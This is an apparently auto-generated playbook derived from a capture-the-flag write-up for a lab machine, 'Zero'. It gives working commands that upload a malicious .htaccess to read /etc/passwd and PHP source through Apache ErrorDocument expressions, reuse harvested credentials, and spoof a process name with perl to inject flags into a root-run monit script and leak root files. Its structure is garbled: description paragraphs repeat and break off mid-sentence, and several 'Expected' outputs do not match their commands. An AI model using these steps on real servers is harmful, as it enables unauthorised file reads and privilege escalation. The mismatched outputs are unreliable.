# Zero

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E10F97941000CD7D`
> Repository: hax1ng/machines
> Original path: Zero/Zero_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Zero/Zero_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Zero is a Linux machine running a "free home page hosting" web application that lets users sign up for SFTP accounts to upload static HTML pages. The attack chain starts by abusing Apache's ErrorDocument directive with expression-based file reading to dump PHP source code containing hardcoded MySQL credentials, which are reused for SSH. Root is obtained by exploiting a monit-driven Apache config check script — injecting extra command-line flags into a fake process to redirect Apache's config directory and startup error log, leaking root-owned files through config parse errors.

## Concept

Reproduce the documented solution for Zero and recover the flag.

## Objective

Reproduce the documented solution for Zero and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Port Scanning
- Service Enumeration
- Service Enumeration (command 2)
- Exploitation — Step by Step

## Tools

nmap, gobuster, curl, python, file

## Phases

### recon: Port Scanning

Command: Key results: Only two ports — very small attack surface. The HTTP title said "Page moved." and redirected to /index.php.

```bash
nmap -sC -sV -p-  -oN scans/full_tcp.txt --min-rate 5000
```

### enumeration: Service Enumeration

Web (port 80): The site is called "Zero" — a free home page hosting service. It advertises "Secure SFTP Upload" and "Static file hosting." The navbar links to /index.php (home) and /stats.php (statistics). Key pages discovered: /signup.php — "Express checkout" with a button that calls /get-credentials-please-do-not-spam-this-thanks.php via AJAX /stats.php — Shows live stats: registered users, pages hosted, open web sockets, system load, uptime, admins logged in /info.php — Full phpinfo page /att

```bash
gobuster dir -u http://zero.vl/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt -t 50
```

**Expected:** Username: zro-7bdd52d9
Password:

### enumeration: Service Enumeration (command 2)

Web (port 80): The site is called "Zero" — a free home page hosting service. It advertises "Secure SFTP Upload" and "Static file hosting." The navbar links to /index.php (home) and /stats.php (statistics). Key pages discovered: /signup.php — "Express checkout" with a button that calls /get-credentials-please-do-not-spam-this-thanks.php via AJAX /stats.php — Shows live stats: registered users, pages hosted, open web sockets, system load, uptime, admins logged in /info.php — Full phpinfo page /att

Documented artifact:
/                    (root:root, drwxr-xr-x)
/public_html/        (user:user, drwxr-xr-x)
/public_html/.htaccess  (root:root) — "Header always set X-Zero-Customer 'zro-7bdd52d9'"
/public_html/index.html (user:user) — Default "Nothing here." page

**Expected:** Username: zro-7bdd52d9
Password:

### exploitation: Exploitation — Step by Step

Step 1: Create a subdirectory and upload a malicious .htaccess Step 2: Trigger the file read by requesting a nonexistent URL This returned the full /etc/passwd file! Notable users: zroadmin (UID 666) has a bash shell — looks like an admin account for the hosting platform. Step 3: Read PHP source files to find credentials PHP files get executed when read via %{file:} (Apache embeds the content, but the response still goes through mod_php). However, using cat -v to view the raw response reveals th

```bash
# Create the .htaccess with file-read expression
printf 'ErrorDocument 404 "%%{file:/etc/passwd}"\n' > /tmp/.htaccess_rf

# Upload via SFTP
sshpass -p '0cf65919' sftp zro-7bdd52d9@zero.vl <<'EOF'
cd public_html
mkdir subdir
cd subdir
put /tmp/.htaccess_rf .htaccess
EOF
```

**Expected:** ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
zroadmin:x:666:666::/home/zroadmin:/bin/bash
...
uid=666(zroadmin) gid=666(zroadmin) groups=666(zroadmin)

### exploitation: Exploitation — Step by Step (command 2)

Step 1: Create a subdirectory and upload a malicious .htaccess Step 2: Trigger the file read by requesting a nonexistent URL This returned the full /etc/passwd file! Notable users: zroadmin (UID 666) has a bash shell — looks like an admin account for the hosting platform. Step 3: Read PHP source files to find credentials PHP files get executed when read via %{file:} (Apache embeds the content, but the response still goes through mod_php). However, using cat -v to view the raw response reveals th

```bash
curl -s "http://zero.vl/~zro-7bdd52d9/subdir/x"
```

**Expected:** ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
zroadmin:x:666:666::/home/zroadmin:/bin/bash
...
uid=666(zroadmin) gid=666(zroadmin) groups=666(zroadmin)

### exploitation: Exploitation — Step by Step (command 3)

Step 1: Create a subdirectory and upload a malicious .htaccess Step 2: Trigger the file read by requesting a nonexistent URL This returned the full /etc/passwd file! Notable users: zroadmin (UID 666) has a bash shell — looks like an admin account for the hosting platform. Step 3: Read PHP source files to find credentials PHP files get executed when read via %{file:} (Apache embeds the content, but the response still goes through mod_php). However, using cat -v to view the raw response reveals th

```bash
# Update .htaccess to read stats.php
printf 'ErrorDocument 404 "%%{file:/var/www/html/stats.php}"\n' > /tmp/.htaccess_rf
sshpass -p '0cf65919' sftp zro-7bdd52d9@zero.vl <<'EOF'
cd public_html/subdir
put /tmp/.htaccess_rf .htaccess
EOF

curl -s "http://zero.vl/~zro-7bdd52d9/subdir/x" | cat -v
```

**Expected:** ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
zroadmin:x:666:666::/home/zroadmin:/bin/bash
...
uid=666(zroadmin) gid=666(zroadmin) groups=666(zroadmin)

### flag_recovery: Flag

Perform the documented Flag step.

```bash
cat /home/zroadmin/user.txt
```

### recon: Discovery

Process listing revealed monit running as root: Monit's web interface was accessible on localhost:2812 with default credentials (admin:monit, read-only): The monit config files in /etc/monit/conf.d/ were world-readable: /etc/monit/conf.d/zroweb.disabled — Despite the .disabled filename, monit still reads all files in conf.d/: /usr/local/bin/zro.web-confcheck — The confcheck script: This script runs every 60 seconds as root and: 1. Uses pgrep -lfa to find processes matching the zroweb Apache patt

```bash
ps aux | grep monit
```

**Expected:** root  859  /usr/bin/monit -c /etc/monit/monitrc

### recon: Discovery (command 2)

Process listing revealed monit running as root: Monit's web interface was accessible on localhost:2812 with default credentials (admin:monit, read-only): The monit config files in /etc/monit/conf.d/ were world-readable: /etc/monit/conf.d/zroweb.disabled — Despite the .disabled filename, monit still reads all files in conf.d/: /usr/local/bin/zro.web-confcheck — The confcheck script: This script runs every 60 seconds as root and: 1. Uses pgrep -lfa to find processes matching the zroweb Apache patt

```bash
curl -s http://admin:monit@localhost:2812/_status?format=text
```

**Expected:** root  859  /usr/bin/monit -c /etc/monit/monitrc

### recon: Discovery (command 3)

Process listing revealed monit running as root: Monit's web interface was accessible on localhost:2812 with default credentials (admin:monit, read-only): The monit config files in /etc/monit/conf.d/ were world-readable: /etc/monit/conf.d/zroweb.disabled — Despite the .disabled filename, monit still reads all files in conf.d/: /usr/local/bin/zro.web-confcheck — The confcheck script: This script runs every 60 seconds as root and: 1. Uses pgrep -lfa to find processes matching the zroweb Apache patt

Documented artifact:
check process zroweb matching "^/opt/zroweb/sbin/apache2 -k start -d /opt/zroweb/conf/"
    if cpu > 101% then alert

check program zroweb-confcheck with path /usr/local/bin/zro.web-confcheck
    if status != 0 then alert

**Expected:** root  859  /usr/bin/monit -c /etc/monit/monitrc

### exploitation: Exploitation

Step 1: Create a malicious Apache config directory The config loads the minimum required modules, then uses Include to try parsing /root/root.txt as Apache configuration. Since the flag is a hex string (not a valid Apache directive), this will produce a syntax error containing the flag's content. Step 2: Start a fake process with injected flags This creates a process whose command line: Matches the pgrep regex (^/opt/zroweb/sbin/apache2.-k.start.-d./opt/zroweb/conf) Injects -d /dev/shm/malconf —

```bash
mkdir -p /dev/shm/malconf

cat > /dev/shm/malconf/apache2.conf << 'APACHECONF'
ServerRoot "/etc/apache2"
LoadModule mpm_prefork_module /usr/lib/apache2/modules/mod_mpm_prefork.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
Include /root/root.txt
APACHECONF
```

**Expected:** Output: Apache (running as root) read /root/root.

### exploitation: Exploitation (command 2)

Step 1: Create a malicious Apache config directory The config loads the minimum required modules, then uses Include to try parsing /root/root.txt as Apache configuration. Since the flag is a hex string (not a valid Apache directive), this will produce a syntax error containing the flag's content. Step 2: Start a fake process with injected flags This creates a process whose command line: Matches the pgrep regex (^/opt/zroweb/sbin/apache2.-k.start.-d./opt/zroweb/conf) Injects -d /dev/shm/malconf —

```bash
perl -e '$0 = "/opt/zroweb/sbin/apache2 -k start -d /opt/zroweb/conf -d /dev/shm/malconf -E /dev/shm/malconf/startup.log"; sleep 300' &
```

**Expected:** Output: Apache (running as root) read /root/root.

## Lessons Learned

- Apache expressions in .htaccess are a powerful and often-overlooked file-read primitive. ErrorDocument 404 "%{file:/path}" reads arbitrary files when AllowOverride FileInfo is set — even when PHP is disabled for the directory.
- Monit conf.d/ reads ALL files regardless of extension — a file named zroweb.disabled is still active config. The .disabled suffix is just a naming convention, not a functional disable.
- Process command-line injection via pgrep — when a script uses pgrep to extract a command line and then executes a modified version of it, you can influence the executed command by creating a fake process with extra arguments. Perl's $0 assignment or Python's setproctitle make this trivial.
- Apache -d flag last-wins — when multiple -d (ServerRoot) flags are given, Apache uses the last one. Combined with -E (startup error log), this provides both config control and output capture.
- Password reuse remains one of the most reliable escalation paths. The MySQL password for zroadmin was identical to the SSH password.

## Source

- Repository: `hax1ng/machines`
- Path: `Zero/Zero_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Zero/Zero_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
